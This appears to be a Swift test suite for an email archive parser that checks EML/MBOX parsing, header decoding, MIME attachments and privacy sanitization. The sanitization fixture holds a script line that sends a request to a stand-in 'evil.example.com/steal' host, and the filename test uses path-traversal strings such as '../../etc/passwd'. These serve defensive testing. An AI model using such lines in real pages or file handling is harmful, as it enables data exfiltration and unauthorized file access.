import Foundation
import Testing
@testable import PlumeModels
@testable import PlumeAttachmentsKit

@Suite("Local Archive EML & MBOX Parser Tests")
struct LocalArchiveParserTests {
    // MARK: - EML & MBOX Parsing + Round-Trip

    @Test("Parses single RFC 5322 .eml message with folded headers and date timestamp")
    func singleEmlParsing() {
        let eml = """
        From: Alice Chen <alice@example.com>
        To: Bob Lin <bob@example.com>
        Cc: legal@example.com
        Subject: Quarterly Compliance
         Review & Sign-off
        Date: Mon, 15 Dec 2025 14:30:00 +0800
        Message-ID: <eml-101@example.com>
        Content-Type: text/plain; charset="utf-8"

        Hello Bob,
        Please review the Q4 compliance pack before Friday.
        """

        let result = LocalArchiveParser.parse(
            data: Data(eml.utf8),
            fileName: "compliance-review.eml"
        )

        #expect(result.kind == .eml)
        #expect(result.sourceName == "compliance-review.eml")
        #expect(result.messages.count == 1)
        #expect(!result.isTruncated)

        let msg = result.messages[0]
        #expect(msg.from == "Alice Chen <alice@example.com>")
        #expect(msg.to == "Bob Lin <bob@example.com>")
        #expect(msg.cc == "legal@example.com")
        #expect(msg.subject == "Quarterly Compliance Review & Sign-off")
        #expect(msg.messageId == "<eml-101@example.com>")
        #expect(msg.dateTs == 1_765_780_200)
        #expect(msg.plainBody.contains("Please review the Q4 compliance pack"))
        #expect(msg.sanitizedPreviewText.contains("Please review the Q4 compliance pack"))
        #expect(!msg.hasHtml)
        #expect(msg.blockedRemoteImageCount == 0)
        #expect(msg.blockedScriptCount == 0)
    }

    @Test("Splits multi-message .mbox, unescapes >From , and preserves round-trip via exportMbox")
    func mboxSplitAndRoundTripExport() {
        let mbox = """
        From alice@example.com Mon Dec 15 06:30:00 2025
        From: Alice <alice@example.com>
        To: Bob <bob@example.com>
        Subject: First MBOX Message
        Date: Mon, 15 Dec 2025 06:30:00 +0000
        Message-ID: <mbox-1@example.com>

        Hi Bob,
        >From the desk of Alice:
        >>From nested quote check.

        From bob@example.com Tue Dec 16 09:00:00 2025
        From: Bob <bob@example.com>
        To: Alice <alice@example.com>
        Subject: Second MBOX Message
        Date: Tue, 16 Dec 2025 09:00:00 +0000
        Message-ID: <mbox-2@example.com>

        Thanks Alice, received!
        """

        let split = LocalArchiveParser.splitMboxMessages(raw: mbox)
        #expect(split.count == 2)
        #expect(split[0].contains("\nFrom the desk of Alice:\n"))
        #expect(split[0].contains("\n>From nested quote check."))
        #expect(!split[0].hasPrefix("From alice@example.com"))

        let parsed = LocalArchiveParser.parse(data: Data(mbox.utf8), fileName: "takeout.mbox")
        #expect(parsed.kind == .mbox)
        #expect(parsed.messages.count == 2)
        #expect(parsed.messages[0].plainBody.contains("From the desk of Alice:"))
        #expect(parsed.messages[0].plainBody.contains(">From nested quote check."))
        #expect(parsed.messages[1].subject == "Second MBOX Message")

        let exported = LocalArchiveParser.exportMbox(messages: parsed.messages)
        #expect(exported.contains(">From the desk of Alice:"))
        #expect(exported.contains(">>From nested quote check."))

        let reparsed = LocalArchiveParser.parse(data: Data(exported.utf8), fileName: "roundtrip.mbox")
        #expect(reparsed.messages.count == 2)
        #expect(reparsed.messages[0].subject == parsed.messages[0].subject)
        #expect(reparsed.messages[0].plainBody.contains("From the desk of Alice:"))
        #expect(reparsed.messages[0].plainBody.contains(">From nested quote check."))
        #expect(reparsed.messages[1].plainBody.contains("Thanks Alice, received!"))
    }

    // MARK: - RFC 2047 & Quoted-Printable

    @Test("Decodes RFC 2047 Base64 and Q-encoding across UTF-8, ISO-8859-1, and GB18030")
    func rfc2047HeaderDecoding() {
        let utf8Base64 = "=?UTF-8?B?\(Data("2026年度财务结算".utf8).base64EncodedString())?="
        #expect(LocalArchiveParser.decodeRFC2047(utf8Base64) == "2026年度财务结算")

        let adjacentWords = "=?UTF-8?B?5L2g5aW9?= \r\n =?UTF-8?B?5LiW55WM?="
        #expect(LocalArchiveParser.decodeRFC2047(adjacentWords) == "你好世界")

        let qLatin = "=?ISO-8859-1?Q?Caf=E9_M=FCnchen_Report?="
        #expect(LocalArchiveParser.decodeRFC2047(qLatin) == "Café München Report")

        let gbEncoding = CFStringConvertEncodingToNSStringEncoding(
            CFStringEncoding(CFStringEncodings.GB_18030_2000.rawValue)
        )
        let gbStringEncoding = String.Encoding(rawValue: gbEncoding)
        let gbData = "测试中文GBK".data(using: gbStringEncoding)!
        let gbToken = "=?GBK?B?\(gbData.base64EncodedString())?="
        #expect(LocalArchiveParser.decodeRFC2047(gbToken) == "测试中文GBK")
    }

    @Test("Decodes Quoted-Printable body with soft breaks and preserves literal underscores")
    func quotedPrintableBodyDecoding() {
        let qpInput = "Invoice_ID=3A 2026-001=\r\n_VERIFIED\r\nAmount=3A =E2=82=AC120.50"
        let decoded = LocalArchiveParser.decodeQuotedPrintable(qpInput, charset: "utf-8")
        let text = String(data: decoded, encoding: .utf8)
        #expect(text == "Invoice_ID: 2026-001_VERIFIED\nAmount: €120.50")
    }

    // MARK: - Multipart MIME & Attachments

    @Test("Parses nested multipart/mixed and multipart/alternative with attachment extraction")
    func multipartNestedMimeAndAttachments() {
        let attachmentPayload = Data("id,amount\n1,420.50\n".utf8)
        let attachmentB64 = attachmentPayload.base64EncodedString()
        let raw = """
        From: Finance <finance@example.com>
        To: CFO <cfo@example.com>
        Subject: =?UTF-8?B?5pyI5bqm5oql6KGo?=
        Date: Wed, 17 Dec 2025 10:15:00 +0000
        Message-ID: <mime-1@example.com>
        MIME-Version: 1.0
        Content-Type: multipart/mixed; boundary="MIXED_BOUNDARY"

        --MIXED_BOUNDARY
        Content-Type: multipart/alternative; boundary="ALT_BOUNDARY"

        --ALT_BOUNDARY
        Content-Type: text/plain; charset="utf-8"
        Content-Transfer-Encoding: quoted-printable

        Please see attached ledger=2E

        --ALT_BOUNDARY
        Content-Type: text/html; charset="utf-8"

        <html><body><p>Please see attached <b>ledger</b>.</p></body></html>

        --ALT_BOUNDARY--

        --MIXED_BOUNDARY
        Content-Type: text/csv; name="ledger_2026.csv"
        Content-Disposition: attachment; filename="=?UTF-8?B?5pyI5bqm6LSm5Y2VXzIwMjYuY3N2?="
        Content-Transfer-Encoding: base64

        \(attachmentB64)

        --MIXED_BOUNDARY--
        """

        let result = LocalArchiveParser.parse(data: Data(raw.utf8), fileName: "finance.eml")
        #expect(result.messages.count == 1)

        let msg = result.messages[0]
        #expect(msg.subject == "月度报表")
        #expect(msg.hasHtml)
        #expect(msg.plainBody.contains("Please see attached ledger."))
        #expect(msg.attachments.count == 1)

        let att = msg.attachments[0]
        #expect(att.filename == "月度账单_2026.csv")
        #expect(att.safeFilename == "月度账单_2026.csv")
        #expect(att.contentType == "text/csv")
        #expect(att.data == attachmentPayload)
        #expect(att.sizeBytes == attachmentPayload.count)
    }

    // MARK: - HTML Privacy Sanitization & Filename Safety

    @Test("Counts and strips HTML scripts, remote tracking pixels, and CSS url() trackers")
    func htmlTrackerCountingAndSanitization() {
        let eml = """
        From: Promo <promo@tracker.example>
        To: User <user@example.com>
        Subject: Newsletter With Trackers
        Date: Thu, 18 Dec 2025 12:00:00 +0000
        MIME-Version: 1.0
        Content-Type: text/html; charset="utf-8"

        <html>
          <head>
            <style>.hero { background-image: url('https://track.example.com/bg.png'); }</style>
            <script>fetch("https://evil.example.com/steal");</script>
          </head>
          <body>
            <h1>Weekly Update</h1>
            <p>Welcome &amp; read our notes.</p>
            <img src="https://pixel.example.com/open.gif?id=42" width="1" height="1" />
            <img src="http://cdn.example.com/banner.jpg" />
            <img src="cid:inline-logo@example.com" />
            <script type="text/javascript">alert(1)</script>
          </body>
        </html>
        """

        let result = LocalArchiveParser.parse(data: Data(eml.utf8), fileName: "newsletter.eml")
        let msg = result.messages[0]

        #expect(msg.hasHtml)
        #expect(msg.blockedScriptCount == 2)
        #expect(msg.blockedRemoteImageCount == 3)
        #expect(msg.totalBlockedTrackerCount == 5)
        #expect(!msg.sanitizedPreviewText.contains("fetch("))
        #expect(!msg.sanitizedPreviewText.contains("alert(1)"))
        #expect(!msg.sanitizedPreviewText.contains("background-image"))
        #expect(msg.sanitizedPreviewText.contains("Weekly Update"))
        #expect(msg.sanitizedPreviewText.contains("Welcome & read our notes."))
    }

    @Test("Sanitizes attachment filenames against path traversal and control characters")
    func filenameSanitizationAgainstTraversal() {
        #expect(LocalArchiveParser.sanitizeFilename("../../etc/passwd") == "passwd")
        #expect(LocalArchiveParser.sanitizeFilename("..\\..\\Windows\\System32\\cmd.exe") == "cmd.exe")
        #expect(LocalArchiveParser.sanitizeFilename(".env.secret") == "env.secret")
        #expect(LocalArchiveParser.sanitizeFilename("..") == "attachment.bin")
        #expect(LocalArchiveParser.sanitizeFilename("   ") == "attachment.bin")
        #expect(LocalArchiveParser.sanitizeFilename("bad\u{0000}name:file.pdf") == "badname_file.pdf")
        #expect(LocalArchiveParser.sanitizeFilename("Q4_Report (Final).pdf") == "Q4_Report (Final).pdf")
    }

    // MARK: - Truncation, Filtering, Sorting & Demo Archive

    @Test("Enforces maxMessages cap and marks result as truncated with warning")
    func maxMessagesTruncationGuard() {
        var entries: [String] = []
        for idx in 1...5 {
            entries.append("""
            From sender\(idx)@example.com Thu Dec 18 12:00:0\(idx) 2025
            From: Sender \(idx) <sender\(idx)@example.com>
            Subject: Message #\(idx)
            Date: Thu, 18 Dec 2025 12:00:0\(idx) +0000

            Body \(idx)
            """)
        }
        let mbox = entries.joined(separator: "\n")
        let result = LocalArchiveParser.parse(
            data: Data(mbox.utf8),
            fileName: "large.mbox",
            maxFileBytes: 64 * 1024 * 1024,
            maxMessages: 3
        )

        #expect(result.messages.count == 3)
        #expect(result.isTruncated)
        #expect(!result.warnings.isEmpty)
    }

    @Test("Parses file URLs with bounded I/O and handles missing, empty, and oversized files")
    func parseURLAndFileSizeCap() throws {
        let tmpDir = FileManager.default.temporaryDirectory
            .appendingPathComponent("plume-local-archive-test-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: tmpDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: tmpDir) }

        let emlURL = tmpDir.appendingPathComponent("sample.eml")
        let emlContent = """
        From: Sender <sender@example.com>
        To: Receiver <receiver@example.com>
        Subject: Disk EML Check
        Date: Fri, 19 Dec 2025 10:00:00 +0000

        Body content for disk URL test and truncation test.
        """
        try Data(emlContent.utf8).write(to: emlURL)

        let parsed = try LocalArchiveParser.parseURL(emlURL, localeCode: "en")
        #expect(parsed.kind == .eml)
        #expect(parsed.messages.count == 1)
        #expect(parsed.messages[0].subject == "Disk EML Check")
        #expect(!parsed.isTruncated)
        #expect(LocalArchiveParser.exportEml(for: parsed.messages[0]) == Data(parsed.messages[0].rawSource.utf8))

        let capped = try LocalArchiveParser.parseURL(emlURL, maxFileBytes: 64, localeCode: "zh-Hans")
        #expect(capped.isTruncated)
        #expect(!capped.warnings.isEmpty)

        let emptyURL = tmpDir.appendingPathComponent("empty.mbox")
        try Data().write(to: emptyURL)
        #expect(throws: LocalArchiveParserError.emptyArchive) {
            try LocalArchiveParser.parseURL(emptyURL)
        }

        let missingURL = tmpDir.appendingPathComponent("missing.eml")
        #expect(throws: LocalArchiveParserError.unreadableFile(missingURL.path)) {
            try LocalArchiveParser.parseURL(missingURL)
        }
    }

    @Test("Filters by query and attachment presence and sorts newest/oldest/largest")
    func filterAndSortMessages() {
        let demo = LocalArchiveParser.sampleDemoArchive(localeCode: "zh-Hans")
        #expect(demo.kind == .mbox)
        #expect(demo.messages.count == 5)
        #expect(!demo.isTruncated)
        #expect(demo.messages.contains { $0.hasBlockedTrackers })
        #expect(demo.messages.contains { !$0.attachments.isEmpty })

        let attachmentsOnly = LocalArchiveParser.filterAndSort(
            demo.messages,
            query: "",
            attachmentsOnly: true,
            sort: .newest
        )
        #expect(!attachmentsOnly.isEmpty)
        #expect(attachmentsOnly.allSatisfy { !$0.attachments.isEmpty })

        let oldest = LocalArchiveParser.filterAndSort(
            demo.messages,
            query: "",
            attachmentsOnly: false,
            sort: .oldest
        )
        let newest = LocalArchiveParser.filterAndSort(
            demo.messages,
            query: "",
            attachmentsOnly: false,
            sort: .newest
        )
        if let firstOld = oldest.first?.dateTs, let firstNew = newest.first?.dateTs {
            #expect(firstOld <= firstNew)
        }

        let largest = LocalArchiveParser.filterAndSort(
            demo.messages,
            query: "",
            attachmentsOnly: false,
            sort: .largest
        )
        if largest.count >= 2 {
            #expect(largest[0].sizeBytes >= largest[1].sizeBytes)
        }

        let markdown = LocalArchiveParser.exportMarkdown(for: demo.messages[0], localeCode: "zh-Hans")
        #expect(markdown.contains(demo.messages[0].displaySubject(localeCode: "zh-Hans")))
        #expect(markdown.contains(demo.messages[0].from))
    }

    // MARK: - Localization Parity

    @Test("LocalArchiveL10n has 100% EN and ZH-Hans key parity with non-empty values")
    func l10nEnAndZhHansParity() {
        let enKeys = Set(LocalArchiveL10n.enTable.keys)
        let zhKeys = Set(LocalArchiveL10n.zhHansTable.keys)
        #expect(enKeys == zhKeys)
        #expect(!enKeys.isEmpty)

        for key in enKeys {
            let enValue = LocalArchiveL10n.enTable[key] ?? ""
            let zhValue = LocalArchiveL10n.zhHansTable[key] ?? ""
            #expect(!enValue.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty)
            #expect(!zhValue.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty)
        }

        #expect(LocalArchiveL10n.resolvedLocaleCode(from: "zh_CN") == "zh-Hans")
        #expect(LocalArchiveL10n.resolvedLocaleCode(from: "en_US") == "en")
    }
}
